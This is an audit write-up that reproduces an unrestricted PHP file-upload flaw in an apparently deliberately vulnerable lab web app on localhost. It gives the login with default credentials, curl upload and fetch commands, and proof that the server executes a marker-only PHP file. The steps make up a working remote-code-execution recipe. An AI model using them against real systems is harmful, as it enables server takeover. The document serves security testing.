# H6 Independent Audit — Unrestricted File Upload (PHP execution)

**Hypothesis:** Upload form at `vulnerabilities/upload/` does not validate file type/content; a PHP webshell can be uploaded and executed.  
**Class:** file-upload  
**Location:** vulnerabilities/upload/  
**Auditor method:** independent reproduction (no verifier evidence consulted)  
**Target:** http://localhost:4280  
**Security level:** low  
**Auth:** admin / password; PHPSESSID + security=low  

## Success criterion (auditor-defined)

1. Multipart POST of a `.php` file that only echoes a unique marker (not a full shell) is accepted.
2. Subsequent GET of the stored file returns the **executed** PHP output (the marker string), not the raw source.

## Steps performed

### 1. Login and set security=low

- GET `http://localhost:4280/login.php` → extract `user_token`
- POST credentials `username=admin&password=password&Login=Login&user_token=...` → 302 to index.php
- Session cookie: `PHPSESSID=vhs2mgetoofgrt6qvkcqpn2vb5`
- POST `security.php` with `security=low` → cookie `security=low`

### 2. Inspect upload form

GET `http://localhost:4280/vulnerabilities/upload/` (security=low) shows:

```html
<form enctype="multipart/form-data" action="#" method="POST">
<input type="hidden" name="MAX_FILE_SIZE" value="100000" />
<input name="uploaded" type="file" />
<input type="submit" name="Upload" value="Upload" />
</form>
```

No client-side type restriction beyond the UI label “Choose an image”.

### 3. Craft unique marker PHP (echo only)

Filename: `audit_h6_marker_AUDIT_H6_1785688320_62841_b67a9201.php`  
Body:

```php
<?php echo "AUDIT_H6_1785688320_62841_b67a9201"; ?>
```

Marker chosen to be unique to this audit run so a positive response cannot be a stale prior upload.

### 4. Upload

```bash
curl -b <session> \
  -F "MAX_FILE_SIZE=100000" \
  -F "uploaded=@audit_h6_marker_AUDIT_H6_1785688320_62841_b67a9201.php;type=application/x-php" \
  -F "Upload=Upload" \
  http://localhost:4280/vulnerabilities/upload/
```

**Response (HTTP 200)** contained:

```text
<pre>../../hackable/uploads/audit_h6_marker_AUDIT_H6_1785688320_62841_b67a9201.php succesfully uploaded!</pre>
```

### 5. Execute uploaded file

```bash
curl -b <session> \
  http://localhost:4280/hackable/uploads/audit_h6_marker_AUDIT_H6_1785688320_62841_b67a9201.php
```

**Response:**

| Field | Value |
|-------|--------|
| HTTP status | 200 |
| Content-Type | text/html; charset=UTF-8 |
| Body | `AUDIT_H6_1785688320_62841_b67a9201` |
| Raw `<?php` in body? | No (source not leaked; interpreter ran the file) |

## Verdict

**audited-confirmed**

The upload endpoint accepts an arbitrary `.php` payload with no effective type/content validation at security=low, stores it under a web-accessible path (`hackable/uploads/`), and Apache/PHP executes it on request. That is equivalent impact to a webshell (RCE) even though this test used a non-interactive marker-only payload.

## Notes

- Independent payload and filename; verifier evidence not read.
- Marker-only file used deliberately to demonstrate code execution without deploying an interactive shell.
